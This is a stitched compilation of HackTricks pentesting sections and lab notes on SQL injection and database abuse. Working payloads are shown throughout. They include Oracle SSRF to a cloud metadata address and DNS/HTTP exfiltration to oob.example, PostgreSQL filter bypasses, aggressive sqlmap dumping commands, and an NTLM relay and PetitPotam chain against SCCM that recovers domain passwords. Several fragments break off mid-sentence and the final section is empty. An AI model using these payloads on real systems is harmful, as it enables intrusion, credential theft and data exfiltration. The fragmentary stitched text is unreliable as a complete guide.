Having `EXECUTE` on a networking package and having permission to reach a target are separate conditions. Since Oracle 11g, fine-grained network ACLs cover `UTL_TCP`, `UTL_SMTP`, `UTL_MAIL`, `UTL_HTTP`, `UTL_INADDR`, `DBMS_LDAP`, and `HttpUriType`. Relevant privileges include `connect`/protocol-specific privileges for sockets and `resolve` for DNS. Port ranges, exact hosts, domains, wildcard domains, and IP subnets can have different results. An unprivileged account can inspect its evaluated entries through `USER_HOST_ACES`:

```sql
SELECT host, lower_port, upper_port, privilege, status FROM user_host_aces ORDER BY host, lower_port, upper_port, privilege;
```

For one candidate host, reproduce Oracle's host-precedence evaluation rather than assuming that a broad-looking entry wins:

```sql
SELECT host, lower_port, upper_port, privilege, status FROM ( SELECT a.*, DBMS_NETWORK_ACL_UTILITY.CONTAINS_HOST('10.0.0.5', host) AS precedence FROM user_host_aces a ) WHERE precedence IS NOT NULL ORDER BY precedence DESC, lower_port NULLS LAST, upper_port NULLS LAST;
```

Useful failure signals are: - `ORA-24247`: the evaluated ACL denied the operation. - `ORA-29257`: DNS was attempted but the …

> Source: HackTricks

---

## PL/SQL wrappers and hardening notes

When direct package calls fail, application-owned PL/SQL wrappers are worth reviewing, but their object grants, input validation, effective principal, and actual call path must be inspected; the mere presence of a wrapper does not prove that a network call is reachable. Oracle evaluates external-service permissions through the configured host and wallet ACLs. Defensively, bind variables remain the primary SQL-injection fix. In addition, revoke unnecessary `EXECUTE` grants on network packages, restrict ACLs to exact destinations and ports, block database-server access to link-local metadata addresses at the egress layer, and audit calls from unexpected schemas. These controls limit the SSRF/OOB impact if an injection bug survives.

> Source: HackTricks

---

## Stateful `UTL_HTTP`: headers, methods, redirects and TLS

The one-line `UTL_HTTP.REQUEST` helper is insufficient for targets that require non-`GET` methods or headers. `BEGIN_REQUEST` plus `SET_HEADER` can reach authenticated internal APIs and metadata services that reject headerless legacy requests. Keep timeouts short during internal discovery and close every response to avoid exhausting session resources. ```sql DECLARE req UTL_HTTP.req; resp UTL_HTTP.resp; BEGIN UTL_HTTP.SET_DETAILED_EXCP_SUPPORT(TRUE); UTL_HTTP.SET_TRANSFER_TIMEOUT(3); req := UTL_HTTP.BEGIN_REQUEST( 'http://169.254.169.254/computeMetadata/v1/instance/id', 'GET'); UTL_HTTP.SET_HEADER(req, 'Metadata-Flavor', 'Google'); resp := UTL_HTTP.GET_RESPONSE(req); DBMS_OUTPUT.PUT_LINE(resp.status_code); UTL_HTTP.END_RESPONSE(resp); END; / ``` `SET_FOLLOW_REDIRECT` controls redirect following and can be applied to the session or a request. HTTPS also needs a usable trust store. On releases/updates that support the operating-system certificate store, `wallet_path => 'system:'` may make HTTPS callouts succeed without a hand-built Oracle wallet; older installations generally require a configured wallet. Host ACL checks still apply. ```sql SELECT UTL_HTTP.REQUEST( …
```

> Source: HackTricks

---

## `DBMS_CLOUD.SEND_REQUEST` on cloud-enabled deployments

Autonomous Database and installations that expose `DBMS_CLOUD` provide another HTTP primitive. `SEND_REQUEST` supports `GET`, `PUT`, `POST`, `HEAD`, and `DELETE`, custom JSON-formatted headers, and request bodies. For an anonymous endpoint, `credential_name => NULL` can be used; cloud-native APIs normally need a compatible stored credential or resource principal.

```sql
DECLARE resp DBMS_CLOUD_TYPES.resp; BEGIN resp := DBMS_CLOUD.SEND_REQUEST( credential_name => NULL, uri => 'https://oob.example/db', method => DBMS_CLOUD.METHOD_GET, headers => JSON_OBJECT('X-DB-User' VALUE SYS_CONTEXT('USERENV','SESSION_USER')) ); DBMS_OUTPUT.PUT_LINE(DBMS_CLOUD.GET_RESPONSE_TEXT(resp)); END; /
```

Check `ALL_CREDENTIALS`/`USER_CREDENTIALS` for credential names visible to the session, but do not expect clear-text secrets. Availability, URI allowlists, authentication behavior, and outbound filtering differ between Autonomous and customer-managed installations. Also, the documented `timeout` argument controls polling for asynchronous work requests; it is not a general synchronous TCP connect/read timeout.

> Source: HackTricks

---

## `UTL_INADDR` — DNS exfiltration and host discovery

`UTL_INADDR.GET_HOST_ADDRESS` forces name resolution, which is useful when the SQL response is blind. Encode the value before placing it in a label: raw database strings can contain dots or characters that are invalid in DNS names, and long values must be split into chunks. The following example leaks 20 bytes as a DNS-safe hexadecimal label and adds an index so callbacks can be reordered.

```sql
SELECT UTL_INADDR.GET_HOST_ADDRESS( LOWER(RAWTOHEX(UTL_RAW.CAST_TO_RAW( SUBSTR((SELECT banner FROM v$version WHERE ROWNUM = 1), 1, 20) ))) || '.01.oob.example' ) FROM dual;
```

Contrary to a common assumption, `UTL_INADDR` is **not an ACL bypass** on supported releases. Network ACLs also cover name resolution; an unusable ACL normally produces `ORA-24247`, while an allowed lookup for a nonexistent name normally produces `ORA-29257`. A callback can still be observed even when the SQL expression ultimately raises an error.

> Source: HackTricks

---

## SSRF

Using Oracle to do Out of Band HTTP and DNS requests is well documented but as a means of exfiltrating SQL data in injections. We can always modify these techniques/functions to do other SSRF/XSPA. Installing Oracle can be really painful, especially if you want to set up a quick instance to try out commands. My friend and colleague at [Appsecco](https://appsecco.com), [Abhisek Datta](https://github.com/abhisek), pointed me to [https://github.com/MaksymBilenko/docker-oracle-12c](https://github.com/MaksymBilenko/docker-oracle-12c) that allowed me to setup an instance on a t2.large AWS Ubuntu machine and Docker. I ran the docker command with the `--network="host"` flag so that I could mimic Oracle as an native install with full network access, for the course of this blogpost.

```
docker run -d --network="host" quay.io/maksymbilenko/oracle-12c
```

> Source: HackTricks

---

## Oracle packages that support a URL or a Hostname/Port Number specification <a href="#oracle-packages-that-support-a-url-or-a-hostname-port-number-specification" id="oracle-packages-that-support-a-url-or-a-hostname-port-number-specification"></a>

In order to find any packages and functions that support a host and port specification, I ran a Google search on the [Oracle Database Online Documentation](https://docs.oracle.com/database/121/index.html). Specifically,

```
site:docs.oracle.com inurl:"/database/121/ARPLS" "host"|"hostname" "port"|"portnum"
```

The search returned the following results (not all can be used to perform outbound network) - DBMS_NETWORK_ACL_ADMIN - UTL_SMTP - DBMS_XDB - DBMS_SCHEDULER - DBMS_XDB_CONFIG - DBMS_AQ - UTL_MAIL - DBMS_AQELM - DBMS_NETWORK_ACL_UTILITY - DBMS_MGD_ID_UTL - UTL_TCP - DBMS_MGWADM - DBMS_STREAMS_ADM - UTL_HTTP This crude search obviously skips packages like `DBMS_LDAP` (which allows passing a hostname and port number) as [the documentation page](https://docs.oracle.com/database/121/ARPLS/d_ldap.htm#ARPLS360) simply points you to a [different location](https://docs.oracle.com/database/121/ARPLS/d_ldap.htm#ARPLS360). Hence, there may be other Oracle packages that can be abused to make outbound requests that I may have missed. In any case, let’s take a look at some of the packages that we have discovered and listed above. **DBMS_LDAP.INIT** The `DBMS_LDAP` package allows for access …

> Source: HackTricks

---

## Network Interaction - Privilege Escalation, Port Scanner, NTLM challenge response disclosure & Exfiltration

The PostgreSQL `dblink` module can connect to other PostgreSQL instances and open outbound TCP connections. These features, combined with `COPY FROM`, can enable privilege escalation, port scanning, NTLM challenge-response capture, and exfiltration. See the [detailed attack techniques](network-privesc-port-scanner-and-ntlm-chanllenge-response-disclosure.md).

> Source: HackTricks

---

## **Exfiltration example using dblink and large objects**

You can [**read this example**](dblink-lo_import-data-exfiltration.md) to see a CTF example of **how to load data inside large objects and then exfiltrate the content of large objects inside the username** of the function `dblink_connect`.

> Source: HackTricks

---

## Forbidden quotes

If cannot use quotes for your payload you could bypass this with `CHR` for basic clauses (_character concatenation only works for basic queries such as SELECT, INSERT, DELETE, etc. It does not work for all SQL statements_):

```
SELECT CHR(65) || CHR(87) || CHR(65) || CHR(69);
```

Or with `$`. This queries return the same results:

```
SELECT 'hacktricks'; SELECT $$hacktricks$$; SELECT $TAG$hacktricks$TAG$;
```

> Source: HackTricks

---

## PostgreSQL String functions

Manipulating strings could help you to **bypass WAFs or other restrictions**.\ The PostgreSQL string-functions reference provides useful building blocks for payload construction.

> Source: HackTricks

---

## Stacked Queries

PostgreSQL supports multiple statements in a simple-query message, but whether a SQL-injection sink accepts stacked queries depends on its client library and execution API. Even when a second result cannot be returned cleanly, a time-based side effect such as `pg_sleep` may still be observable.

```
id=1; select pg_sleep(10);-- - 1; SELECT case when (SELECT current_setting('is_superuser'))='on' then pg_sleep(10) end;-- -
```

> Source: HackTricks

---

## Strings in Hex

If you can run **queries** passing them **inside a string** (for example using the **`query_to_xml`** function). **You can use the convert_from to pass the string as hex and bypass filters this way:**

```sql
select encode('select cast(string_agg(table_name, '','') as int) from information_schema.tables', 'hex'), convert_from('\x73656c656374206361737428737472696e675f616767287461626c655f6e616d652c20272c272920617320696e74292066726f6d20696e666f726d6174696f6e5f736368656d612e7461626c6573', 'UTF8'); # Bypass via stacked queries + error based + query_to_xml with hex ;select query_to_xml(convert_from('\x73656c656374206361737428737472696e675f616767287461626c655f6e616d652c20272c272920617320696e74292066726f6d20696e666f726d6174696f6e5f736368656d612e7461626c6573','UTF8'),true,true,'')-- -h # Bypass via boolean + error based + query_to_xml with hex 1 or '1' = (query_to_xml(convert_from('\x73656c656374206361737428737472696e675f616767287461626c655f6e616d652c20272c272920617320696e74292066726f6d20696e666f726d6174696f6e5f736368656d612e7461626c6573','UTF8'),true,true,''))::text-- -
```

> Source: HackTricks

---

## XML tricks

**query_to_xml** This function returns a query result as one XML value, which can collapse many rows into one response. Large results can consume substantial server and client memory.

```sql
SELECT query_to_xml('select * from pg_user',true,true,'');
```

**database_to_xml** This function will dump the whole database in XML format in just 1 row (be careful if the database is very big as you may DoS it or even your own client):

```sql
SELECT database_to_xml(true,true,'');
```

> Source: HackTricks

---

## PostgreSQL `dblink` and `lo_import` Data Exfiltration

In the documented challenge, PostgreSQL's `lo_import` function loads a server-side file as a large object and returns its object identifier (OID). When direct access to the imported object's contents is unavailable, the OID is embedded in a `dblink_connect` connection string and sent to an attacker-controlled PostgreSQL endpoint as an out-of-band exfiltration channel. This technique requires the relevant function privileges, the `dblink` extension, and outbound network access from the database server. The complete challenge solution also explains how to validate each prerequisite and capture the resulting connection.

> Source: HackTricks

---

## SQLMap

This page is a compact operational guide for common sqlmap workflows. The more exhaustive [SQLMap cheatsheet](sqlmap/README.md) includes additional request, file-access, and tuning options.

> Source: HackTricks

---

## DB data

```bash
--all #Retrieve everything --dump #Dump DBMS database table entries --dbs #Names of the available databases --tables #Tables of a database ( -D <DB NAME> ) --columns #Columns of a table ( -D <DB NAME> -T <TABLE NAME> ) -D <DB NAME> -T <TABLE NAME> -C <COLUMN NAME> #Dump column
```

> Source: HackTricks

---

## Internal

```bash
--current-user #Get current user --is-dba #Check if current user is Admin --hostname #Get hostname --users #Get usernames od DB --passwords #Get passwords of users in DB
```

> Source: HackTricks

---

## Help finding boolean injection

```bash
# The --not-string "string" will help finding a string that does not appear in True responses (for finding boolean blind injection) sqlmap -r r.txt -p id --not-string ridiculous --batch
```

> Source: HackTricks

---

## Crawl a website with SQLmap and auto-exploit

```bash
sqlmap -u "http://example.com/" --crawl=1 --random-agent --batch --forms --threads=5 --level=5 --risk=3 --batch = accept default answers without interactive prompts --crawl = set the crawler's maximum link depth --forms = discover and test HTML forms
```

> Source: HackTricks

---

## From Burp/ZAP capture

Capture the request and create a req.txt file

```bash
sqlmap -r req.txt --current-user
```

> Source: HackTricks

---

## Recent switches worth enabling (>=1.9.x)

* **HTTP/2 transport**: `--http2` forces sqlmap to speak HTTP/2 (helpful against front-ends that rate-limit HTTP/1.1 but relax h2). Combine with `--force-ssl` to pin HTTPS. * **Proxy rotation**: `--proxy-file proxies.txt --proxy-freq 3` will rotate through a list, changing proxy every 3 requests to avoid IP-based throttling. * **Offline / purge modes**: `--offline` reuses cached session data without touching the target (zero network traffic), while `--purge` securely wipes the session/output directory when you’re done. * **Mobile UA emulation**: `--mobile` prompts you to spoof a popular smartphone User-Agent, useful on APIs that expose additional fields to mobile clients.

> Source: HackTricks

---

## SQLMap - Cheatsheet

This cheatsheet is the extended sqlmap option reference. For a shorter task-oriented starting point, see the [compact SQLMap guide](../sqlmap.md).

> Source: HackTricks

---

## Generic

```bash
-u "<URL>" -p "<PARAM TO TEST>" --user-agent=SQLMAP --random-agent --threads=10 --risk=3 #MAX --level=5 #MAX --dbms="<KNOWN DB TECH>" --os="<OS>" --technique="UB" #Use only techniques UNION and BLIND in that order (default "BEUSTQ") --batch #Non interactive mode, usually Sqlmap will ask you questions, this accepts the default answers --auth-type="<AUTH>" #HTTP authentication type (Basic, Digest, NTLM or PKI) --auth-cred="<AUTH>" #HTTP authentication credentials (name:password) --proxy=http://127.0.0.1:8080 --union-char "GsFRts2" #Help sqlmap identify union SQLi techniques with a weird union char
```

> Source: HackTricks

---

## DB data

```bash
--all # Enumerate all available information --dump # Dump rows from selected DBMS tables --dbs # Enumerate database names --tables # Enumerate tables in -D <DB NAME> --columns # Enumerate columns in -D <DB NAME> -T <TABLE NAME> -D <DB NAME> -T <TABLE NAME> -C <COLUMN NAME> # Dump one selected column
```

Using [SQLMapping](https://taurusomar.github.io/sqlmapping/) it is a practical tool that generates commands and provides a complete overview, both basic and advanced, for SQLMap. It includes ToolTips that explain each aspect of the tool, detailing every option so that you can improve and understand how to use it efficiently and effectively

> Source: HackTricks

---

## Help finding boolean injection

```bash
# Mark a string that is absent from true responses to calibrate boolean-blind detection sqlmap -r r.txt -p id --not-string ridiculous --batch
```

> Source: HackTricks

---

## Add detection technique

If you found a SQLi but sqlmap didn't detect it, you can force the detection technique with args like `--prefix` or `--suffix`, or if more complex, adding it to the paylaods used by sqlmap in `/usr/share/sqlmap/data/xml/payloads/time_blind.xml` for example for time blind based.

> Source: HackTricks

---

## Crawl a website with SQLmap and auto-exploit

```bash
sqlmap -u "http://example.com/" --crawl=1 --random-agent --batch --forms --threads=5 --level=5 --risk=3 --batch = answer prompts with sqlmap's defaults --crawl = recursively follow links to the requested depth --forms = parse forms and test their input fields
```

> Source: HackTricks

---

## Eval

**Sqlmap** allows the use of `-e` or `--eval` to process each payload before sending it with some python oneliner. This makes very easy and fast to process in custom ways the payload before sending it. In the following example the **flask cookie session** **is signed by flask with the known secret before sending it**:

```bash
sqlmap http://1.1.1.1/sqli --eval "from flask_unsign import session as s; session = s.sign({'uid': session}, secret='SecretExfilratedFromTheMachine')" --cookie="session=*" --dump
```

> Source: HackTricks

---

## Second Order Injection

```bash
# Revisit a separate endpoint after storing the first-order payload python sqlmap.py -r /tmp/r.txt --dbms MySQL --second-order "http://targetapp/wishlist" -v 3 # Joomla administration example sqlmap -r 1.txt -dbms MySQL -second-order "http://<IP/domain>/joomla/administrator/index.php" -D "joomla" -dbs
```

[**Read this post** ](second-order-injection-sqlmap.md)**about how to perform simple and complex second order injections with sqlmap.**

> Source: HackTricks

---

## Second-Order Injection with sqlmap

**sqlmap can exploit second-order SQL injections.**\ You need to provide: - The **request** where the **SQL injection payload** is going to be saved - The **request** where the **payload** will be **executed** The request where the SQL injection payload is saved is **indicated as in any other injection in sqlmap**. The request **where sqlmap can read the output/execution** of the injection can be indicated with `--second-url` or with `--second-req` if you need to indicate a complete request from a file. **Simple second-order example:**

```bash
#Get the SQL payload execution with a GET to a url sqlmap -r login.txt -p username --second-url "http://10.10.10.10/details.php" #Get the SQL payload execution sending a custom request from a file sqlmap -r login.txt -p username --second-req details.txt
```

> Source: HackTricks

---

## Finding and confirming the delayed sink

Do not stop testing when the request that stores a value succeeds. Create a record containing an unmatched delimiter such as `'`, then visit every view, export, moderation, or details endpoint that later consumes that record. If the value remains stored but one of those consumers returns an SQL error, truncates its HTML where the record should be rendered, or otherwise fails, the vulnerable query is probably in that second processing step. For a reflected `UNION` sink, increment the number of selected markers until the delayed page renders again, then replace markers individually with functions such as `version()` or `user()` to locate reflected columns. This confirmation must be repeated through the full **store → retrieve → execute** flow for every payload attempt.

```sql
' UNION SELECT 1,2,3-- - ' UNION SELECT 1,2,3,4,5-- - ' UNION SELECT version(),user(),3,4,5-- -
```

> Source: HackTricks

---

## Important limitations

- Do **not assume** that `--second-req` will replay the same payload inside a `*` placeholder in the second request. If the trigger request also needs the injected value (or a derived version of it), a custom `tamper`, `--preprocess`, or a local proxy is usually required. - Do **not rely on** `--eval` for the second request. Official usage documents `--eval` for the primary request flow; if the second request also needs per-attempt mutations, handle them inside your helper scripts instead. This pattern is especially useful when the payload is stored in places such as: - Filenames or image metadata that are queried later - Registration/profile fields later consumed by admin panels - Sorting/filtering preferences saved server-side and replayed later - Workflow state that is only executed after a preview, export, or moderation action

> Source: HackTricks

---

## Useful switches in real second-order flows

Second-order automation usually fails because the **payload storage request works**, but the **execution request is noisy, stateful, or protected**. When that happens, the following flags are usually more useful than adding more payloads:

```bash
sqlmap -r login.txt -p email \ --second-req second.txt \ --csrf-token csrf \ --csrf-url https://target.tld/profile \ --csrf-method POST \ --live-cookies cookies.txt \ --safe-req keepalive.txt \ --safe-freq 1 \ --string "Welcome back" \ --text-only
```

- `--csrf-token`, `--csrf-url`, `--csrf-method`: Useful when the store or trigger request needs a fresh anti-CSRF token on every attempt. - `--live-cookies`: Reload cookies before each request. Useful when a browser/Burp macro is refreshing session state in the background. - `--safe-req` and `--safe-freq`: Keep the workflow alive when the application logs you out or invalidates the session after a few failed probes. - `--string`, `--not-string`, `--regexp`, `--code`, `--text-only`: Useful when the second-order response contains banners, ads, timestamps, or user-generated junk that makes diffing unstable.

> Source: HackTricks

---

## When `--tamper` is not enough

`tamper.py` is still the easiest way to **register a payload, log out, log in again, and trigger execution**. However, on modern targets it is often cleaner to move some of the logic to **request/response hooks**: - `--preprocess`: Modify the full HTTP request before it is sent. Useful when a second-order flow needs an extra nonce, an extra parameter, or header normalization. - `--postprocess`: Clean the HTTP response before sqlmap compares it. Useful when the second-order sink is wrapped in dynamic HTML and only a small fragment is stable. Example request/response hooks:

```python
#!/usr/bin/env python def preprocess(req): if req.data: req.data += b"&preview=1"
```

```python
#!/usr/bin/env python import re def postprocess(page, headers=None, code=None): page = re.sub(br"Generated at .*?", b"", page or b"") return page, headers, code
```

> Source: HackTricks

---

## Relay the MP machine account to MSSQL

```bash
# 1. Start the relay listener (SMB→TDS) ntlmrelayx.py -ts -t mssql://10.10.10.15 -socks -smb2support # 2. Trigger authentication from the MP (PetitPotam example) python3 PetitPotam.py 10.10.10.20 10.10.10.99 \ -u alice -p P@ssw0rd! -d CONTOSO -dc-ip 10.10.10.10
```

When the coercion fires you should see something like:

```
[*] Authenticating against mssql://10.10.10.15 as CONTOSO/MP01$ SUCCEED [*] SOCKS: Adding CONTOSO/MP01$@10.10.10.15(1433)
```

> Source: HackTricks

---

## Identify OSD policies via stored procedures

Connect through the SOCKS proxy (port 1080 by default):

```bash
proxychains mssqlclient.py CONTOSO/MP01$@10.10.10.15 -windows-auth
```

Switch to the **CM_<SiteCode>** DB (use the 3-digit site code, e.g. `CM_001`).

> Source: HackTricks

---

## Find Unknown-Computer GUIDs (optional)

```sql
USE CM_001; SELECT SMS_Unique_Identifier0 FROM dbo.UnknownSystem_DISC WHERE DiscArchKey = 2; -- 2 = x64, 0 = x86
```

> Source: HackTricks

---

## List assigned policies

```sql
EXEC MP_GetMachinePolicyAssignments N'e9cd8c06-cc50-4b05-a4b2-9c9b5a51bbe7', N'';
```

Each row contains `PolicyAssignmentID`,`Body` (hex), `PolicyID`, `PolicyVersion`. Focus on policies: * **NAAConfig** – Network Access Account creds * **TS_Sequence** – Task Sequence variables (OSDJoinAccount/Password) * **CollectionSettings** – Can contain run-as accounts

> Source: HackTricks

---

## Retrieve full body

If you already have `PolicyID` & `PolicyVersion` you can skip the clientID requirement using:

```sql
EXEC MP_GetPolicyBody N'{083afd7a-b0be-4756-a4ce-c31825050325}', N'2.00';
```

> IMPORTANT: In SSMS increase “Maximum Characters Retrieved” (>65535) or the blob will be truncated.

> Source: HackTricks

---

## Decode & decrypt the blob

```bash
# Remove the UTF-16 BOM, convert from hex → XML echo 'fffe3c003f0078…' | xxd -r -p > policy.xml # Decrypt with PXEthief (7 = decrypt attribute value) python3 pxethief.py 7 $(xmlstarlet sel -t -v "//value/text()" policy.xml)
```

Recovered secrets example:

```
OSDJoinAccount : CONTOSO\\joiner OSDJoinPassword: SuperSecret2025! NetworkAccessUsername: CONTOSO\\SCCM_NAA NetworkAccessPassword: P4ssw0rd123
```

> Source: HackTricks

---

## Relevant SQL roles & procedures

Upon relay the login is mapped to: * `smsdbrole_MP` * `smsdbrole_MPUserSvc` These roles expose dozens of EXEC permissions, the key ones used in this attack are: | Stored Procedure | Purpose | |------------------|---------| | `MP_GetMachinePolicyAssignments` | List policies applied to a `clientID`. | | `MP_GetPolicyBody` / `MP_GetPolicyBodyAfterAuthorization` | Return complete policy body. | | `MP_GetListOfMPsInSiteOSD` | Returned by `MPKEYINFORMATIONMEDIA` path. | You can inspect the full list with:

```sql
SELECT pr.name FROM sys.database_principals AS dp JOIN sys.database_permissions AS pe ON pe.grantee_principal_id = dp.principal_id JOIN sys.objects AS pr ON pr.object_id = pe.major_id WHERE dp.name IN ('smsdbrole_MP','smsdbrole_MPUserSvc') AND pe.permission_name='EXECUTE';
```

> Source: HackTricks

---

## PXE boot media harvesting (SharpPXE)

* **PXE reply over UDP/4011**: send a PXE boot request to a Distribution Point configured for PXE. The proxyDHCP response reveals boot paths such as `SMSBoot\\x64\\pxe\\variables.dat` (encrypted config) and `SMSBoot\\x64\\pxe\\boot.bcd`, plus an optional encrypted key blob. * **Retrieve boot artifacts via TFTP**: use the returned paths to download `variables.dat` over TFTP (unauthenticated). The file is small (a few KB) and contains the encrypted media variables. * **Decrypt or crack**: - If the response includes the decryption key, feed it to **SharpPXE** to decrypt `variables.dat` directly. - If no key is provided (PXE media protected by a custom password), SharpPXE emits a **Hashcat-compatible** `$sccm$aes128$...` hash for offline cracking. After recovering the password, decrypt the file. * **Parse decrypted XML**: plaintext variables contain SCCM deployment metadata (**Management Point URL**, **Site Code**, media GUIDs, and other identifiers). SharpPXE parses them and prints a ready-to-run **SharpSCCM** command with GUID/PFX/site parameters prefilled for follow-on abuse. * **Requirements**: only network reachability to the PXE listener (UDP/4011) and TFTP; no local admin …

> Source: HackTricks

---

## A 500 from a union does not prove wrong column count type mi

METHOD: Do not read a UNION 500 as "wrong number of columns". Type mismatch and arity mismatch return the SAME status code. Isolate the two by varying one variable at a time. OBSERVED, 3 columns confirmed separately via ORDER BY 3-- = 200 and ORDER BY 4-- = 500: ' UNION SELECT 'a','b','c'-- -> 500 (3 string literals) ' UNION SELECT 1,2,3-- -> 500 (3 integers) ' UNION SELECT 1,'2JOO0f',3-- -> 200, rowheader "2JOO0f", cell "$0.03" ' UNION SELECT 1,2,'2JOO0f'-- -> 500 ' UNION SELECT NULL,'2JOO0f',NULL-- -> 200 All five have arity 3, which ORDER BY independently confirmed. Columns 1 and 3 are numeric (price/id), column 2 is the product name and accepts strings. The three 500s are type errors on the numeric columns, not arity errors. DEAD END this caused: reading the 500 from 'a','b','c' as an arity failure would send you hunting for a 4th column that does not exist. The 500 for an all-string and an all-int probe, next to a 200 for a mixed probe, is the tell. TRANSFERABLE: to tell arity from typing, hold the column count fixed and vary only the value types. If mixed types succeed where uniform types fail, arity was always right. TIER: hypothesis. Lab-only, but the 500-is-ambiguous …

---

## Boolean probe under reports vs or 1 1 row count arithmetic d

METHOD: When enumerating "hidden" rows with a targeted boolean probe, always reconcile the count against an unrestricted OR 1=1 baseline. The arithmetic gap is the detector. OBSERVED (PortSwigger lab, SQLi WHERE clause hidden data): / -> 12 products (ids 6-9, 11-14, 16-19) category=' OR released=0-- -> 5 products (ids 1-5) <- target rows, solved category=' OR 1=1-- -> 20 products (ids 1-20) 12 released + 5 unreleased = 17, but OR 1=1 returned 20. Probing the gap: ' OR released IS NULL--+ -> 0 rows ' OR released<>1--+ -> 5 rows, the SAME ids 1-5 So ids 10, 15 and 20 were neither released=1, released=0, nor NULL. The released column was not a clean boolean flag on those rows. TRANSFERABLE LESSON: a targeted probe silently under-reports when the column is not a clean 0/1/NULL flag. released=0 is an INCOMPLETE unreleased enumeration. Do not trust a targeted count without checking it against OR 1=1. NEGATIVE / DEAD ENDS: released IS NULL and released<>1 both looked like valid ways to enumerate the complement, and both failed to reveal the 3 missing ids. Only the unrestricted baseline exposed them. If you had stopped at released=0 you would have believed there were exactly 5 unreleased …

---

## Cookie driven blind sqli the payload must end on an unclosed

METHOD: When the injection point sits inside a quoted string and the app builds the query by concatenating the raw cookie value, the payload must leave the final quote UNCLOSED. Do not balance it yourself. OBSERVED, TrackingId cookie, boolean oracle = presence of the "Welcome back" message: <tid>' AND '1'='1 -> 200, Welcome back present <tid>' AND '1'='1' -> 200, Welcome back ABSENT <-- trailing quote breaks it <tid>' AND 'ab'='ab' -> absent <tid>' OR 'ab'='ab -> present <tid>' AND 'ab'='ab'-- -> absent (trailing comment marker does not rescue it) The app appends its own closing quote after the cookie value, so the correct payload ends mid-string and the app's quote terminates it. Adding my own terminating quote produces a doubled quote that no longer parses. WHY THIS MATTERS: an over-quoted payload returns a clean HTTP 200 with a perfectly normal page. There is no error, no 500, nothing to distinguish it from a genuinely false condition. Every character-equality test in a batch can return false while the oracle is completely healthy.

---

## Cookie driven blind sqli the payload must end on an unclosed

… ly normal page. There is no error, no 500, nothing to distinguish it from a genuinely false condition. Every character-equality test in a batch can return false while the oracle is completely healthy. PROVENANCE CAVEAT, stated plainly: this lab was NOT solved. Length was confirmed as exactly 20 characters and the oracle was verified live, but the 20-character extraction never completed. Treat this note as a payload-syntax finding only, not as a working solution. The payload shape came from PortSwigger's own published solution, so do not treat the payload itself as independently derived. TIER: hypothesis.

---

## Lab randomizes table and column names per instance identifie

METHOD: On this lab the users table and its credential columns carry fresh random suffixes per instance. Any payload memorised from a writeup or a previous solve fails. Discover identifiers at runtime. OBSERVED instance identifiers: table: users_ywjwmr columns: username_fgqhco, password_jovlhc, email (public schema also had "products".)

---

## Lab randomizes table and column names per instance identifie

- -> carlos :: uboqa51lqzla6qhnt0ie wiener :: q7mvtfwbz6iajrl4ujpv administrator :: 3ijs7bq3itv3ezd6d558 6. Logged in as administrator with the extracted password -> lab Solved. ENGINE NOTES: PostgreSQL. sys.objects 500s (SQL Server only). pg_tables and information_schema both work. version() works. There is no FROM dual requirement on PostgreSQL. TRANSFERABLE LESSON: on targets with non-deterministic identifiers, the reusable asset is the DISCOVERY CHAIN, not the payload. Structure the method around information_schema queries that derive names at runtime. TIER: hypothesis. Lab-only.

---

## Lab solved flag can flip on a response that also returned ht

METHOD: A success banner is not proof if the same response was an error. Re-issue a request that renders the required output cleanly before recording the solve. OBSERVED: this payload returned HTTP 500 Internal Server Error AND flipped the lab header to "Solved" on the same page: ' UNION SELECT banner||' <<ROWn>> '||version,NULL FROM (SELECT banner,version FROM v$version ORDER BY rownum=n)-- The page contained "Congratulations, you solved the lab!" alongside "Internal Server Error". The request FAILED (500, zero rendered rows) yet the solve registered. Only after re-working the payload to a clean 200 that rendered the exact target string was the solve genuinely confirmed: LISTAGG(banner, ', ') WITHIN GROUP (ORDER BY rn),NULL FROM (SELECT banner, ROWNUM rn FROM v$version) -> 200, 0 errors, exact required string rendered. TRANSFERABLE LESSON: success indicators and error indicators can appear together. Establish three independent signals before declaring done: (1) HTTP 200, (2) no server error text in the body, (3) the exact expected value actually rendered. A banner satisfying only one of the three is not a solve. GENERALISATION: in any injection workflow, capture status code AND …

---

## Lab solved flag can flip on a response that also returned ht

… the three is not a solve. GENERALISATION: in any injection workflow, capture status code AND body content per request. Snapshotting only the success banner would have recorded a false positive here. TIER: hypothesis. Lab-only, but the method generalises to any success-condition checking.

---

## Locate the string compatible union column by substituting on

METHOD: Rather than "test a column with a string and see what breaks", substitute a candidate value into ONE position at a time and leave the other positions as literal fillers of the right type. The position that returns 200 with the value rendered is the string-compatible column. OBSERVED, 3 columns: ' UNION SELECT '2JOO0f',2,3-- -> 500 col 1 numeric ' UNION SELECT 1,'2JOO0f',3-- -> 200 col 2 STRING, renders ' UNION SELECT 1,2,'2JOO0f'-- -> 500 col 3 numeric Rendered form on success: - rowheader "2JOO0f" plus a sibling cell holding the formatted price. With NULL fillers the row renders as a single - row "2JOO0f" element because both other columns are empty. Note the fillers must match the column's type. Using 1,2,3 as fillers in numeric columns kept those columns valid, so the 200/500 signal isolated position 2 instead of being confused by arity. TRANSFERABLE: this doubles as an arity check. If every single-position substitution 500s, suspect wrong arity; if exactly one returns 200, arity is correct and you have located the text column. TIER: hypothesis. Lab-only.

---

## Mysql version returns the string directly but lab title nami

METHOD: MySQL exposes the version as a plain session variable, no system view needed. Read it in BOTH union columns so it appears twice — confirming column count and the value in one request. OBSERVED (target string was '8.0.42-0ubuntu0.20.04.1'): ' ORDER BY 1-- / 2-- -> 200 ' ORDER BY 3--+ and up -> 500 => 2 columns ' UNION SELECT 'AAA','BBB'-- -> 200, AAA rowheader + BBB cell => both reflected ' UNION SELECT @@version,@@version-- -> 200, "8.0.42-0ubuntu0.20.04.1" in rowheader AND cell, 0 errors USE @@version, not version(). Both work in MySQL but @@version is the conventional form and needs no FROM clause — contrast with Oracle where every SELECT requires FROM dual. Same logical goal, opposite syntax requirement. Cross-engine payloads are not portable. MULTI-ENGINE CAVEAT: despite retrieving the exact required version string, the lab header still read "Not solved". Navigating to a second endpoint (/product?productId=1) is what flipped it to "Solved". The lab title names two engines ("MySQL and Microsoft"), so the same instance likely required solving an equivalent injection against an MSSQL-backed route as well. Retrying the /filter payload alone was not sufficient.

---

## Mysql version returns the string directly but lab title nami

